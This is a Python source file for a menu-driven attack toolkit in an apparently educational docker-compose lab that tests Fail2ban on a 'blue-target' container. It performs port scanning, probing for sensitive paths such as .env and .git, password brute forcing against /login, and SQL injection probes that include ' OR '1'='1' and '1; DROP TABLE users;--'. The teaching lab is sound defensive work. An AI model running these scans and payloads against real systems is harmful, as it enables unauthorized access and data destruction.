"""
red-attacker 攻擊機容器 — 純 Python 標準函式庫撰寫的選單式攻擊工具箱
不依賴 requests / nmap 等第三方套件，刻意只用 socket / urllib，方便逐行解釋原理。
"""
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

TARGET_HOST = "blue-target"  # docker-compose 服務名稱，容器內可用 DNS 解析
TARGET_PORT = 8000
BASE_URL = f"http://{TARGET_HOST}:{TARGET_PORT}"

COMMON_PORTS = [21, 22, 23, 25, 80, 443, 3306, 8000, 8080]
DIR_WORDLIST = [
    "robots.txt", "health", "api", "login",
    "admin", "backup", ".env", "config", ".git",
    "wp-admin", "test", "uploads",
]
PASSWORD_LIST = ["123456", "password", "admin123", "root", "qwerty", "P@ssw0rd123"]
SQLI_PAYLOADS = ["' OR '1'='1", "admin'--", "' UNION SELECT NULL--", "1; DROP TABLE users;--"]


class NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    """停用自動重導向，讓目錄掃描能清楚印出 301/302 與導向位置。"""
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


no_redirect_opener = urllib.request.build_opener(NoRedirectHandler())


def port_scan():
    print(f"\n[*] 基礎埠掃描（模擬 Nmap）→ {TARGET_HOST}")
    for port in COMMON_PORTS:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        result = s.connect_ex((TARGET_HOST, port))
        status = "OPEN" if result == 0 else "closed"
        print(f"    port {port:<5} -> {status}")
        s.close()


def dir_scan():
    print(f"\n[*] 網頁目錄偵查（模擬 Dirb / Gobuster）")
    for word in DIR_WORDLIST:
        url = f"{BASE_URL}/{word}"
        try:
            req = urllib.request.Request(url, method="GET")
            with no_redirect_opener.open(req, timeout=2) as resp:
                print(f"    {url:<34} -> {resp.status} (OK)")
        except urllib.error.HTTPError as e:
            if e.code in (301, 302, 307, 308):
                loc = e.headers.get("Location", "")
                print(f"    {url:<34} -> {e.code} (Redirect -> {loc})")
            elif e.code == 403:
                print(f"    {url:<34} -> {e.code} (Forbidden - 敏感路徑)")
            else:
                print(f"    {url:<34} -> {e.code}")
        except Exception as e:
            print(f"    {url:<34} -> ERROR ({e})")


def brute_force():
    print(f"\n[*] 登入暴力破解（Brute Force）→ /login")
    for i, pwd in enumerate(PASSWORD_LIST, 1):
        data = urllib.parse.urlencode({"username": "admin", "password": pwd}).encode()
        req = urllib.request.Request(f"{BASE_URL}/login", data=data, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=2) as resp:
                print(f"    嘗試 #{i} 密碼={pwd:<14} -> HTTP {resp.status}")
        except urllib.error.HTTPError as e:
            print(f"    嘗試 #{i} 密碼={pwd:<14} -> HTTP {e.code}")
        except Exception as e:
            print(f"    嘗試 #{i} 密碼={pwd:<14} -> 連線失敗，疑似已被 Fail2ban 封鎖：{e}")
            break
        time.sleep(0.3)


def sqli_probe():
    print(f"\n[*] SQL 注入特徵探測（SQLi Probe）→ /search")
    for payload in SQLI_PAYLOADS:
        q = urllib.parse.urlencode({"q": payload})
        url = f"{BASE_URL}/search?{q}"
        try:
            with urllib.request.urlopen(url, timeout=2) as resp:
                print(f"    payload={payload!r:<28} -> HTTP {resp.status}")
        except urllib.error.HTTPError as e:
            print(f"    payload={payload!r:<28} -> HTTP {e.code}")
        except Exception as e:
            print(f"    payload={payload!r:<28} -> ERROR ({e})")


def normal_login_test():
    """模擬正常使用者輸錯 2 次密碼後，第 3 次成功登入，驗證 Fail2ban 不會誤封。"""
    print(f"\n[*] 正常使用者登入測試（2 次失敗後成功）→ /login")
    attempts = [
        ("admin", "wrongpass1", "錯誤密碼 #1"),
        ("admin", "wrongpass2", "錯誤密碼 #2"),
        ("admin", "P@ssw0rd123", "正確密碼 #3"),
    ]
    success = False
    for i, (user, pwd, label) in enumerate(attempts, 1):
        data = urllib.parse.urlencode({"username": user, "password": pwd}).encode()
        req = urllib.request.Request(f"{BASE_URL}/login", data=data, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=2) as resp:
                print(f"    嘗試 #{i} ({label}) -> HTTP {resp.status} (登入成功)")
                if resp.status == 200:
                    success = True
        except urllib.error.HTTPError as e:
            print(f"    嘗試 #{i} ({label}) -> HTTP {e.code} (驗證失敗)")
        except Exception as e:
            print(f"    嘗試 #{i} ({label}) -> 連線失敗：{e}（請確認此 IP 目前未被封鎖）")
            break
        time.sleep(0.5)

    if success:
        print("    [✓] 驗證通過：累積失敗 2 次未達封鎖門檻 (maxretry=3)，第 3 次成功登入，無誤殺狀況。")
    else:
        print("    [!] 測試未完成登入，若剛執行過暴力破解，請先解除 Fail2ban 封鎖後再測。")


def auto_all():
    port_scan()
    dir_scan()
    brute_force()
    sqli_probe()


MENU = """
================= 紅隊攻擊工具箱 (mini-sec-loop) =================
1. 基礎埠掃描         (Port Scan)
2. 網頁目錄偵查       (Dir Scan)
3. 登入暴力破解       (Brute Force)
4. SQL 注入特徵探測   (SQLi Probe)
5. 一鍵全自動攻防演示
6. 登入成功測試       (2 次失敗後第 3 次成功登入)
0. 離開
===================================================================
"""


def main():
    while True:
        print(MENU)
        choice = input("請選擇動作: ").strip()
        if choice == "1":
            port_scan()
        elif choice == "2":
            dir_scan()
        elif choice == "3":
            brute_force()
        elif choice == "4":
            sqli_probe()
        elif choice == "5":
            auto_all()
        elif choice == "6":
            normal_login_test()
        elif choice == "0":
            sys.exit(0)
        else:
            print("無效選項，請重新輸入")


if __name__ == "__main__":
    main()
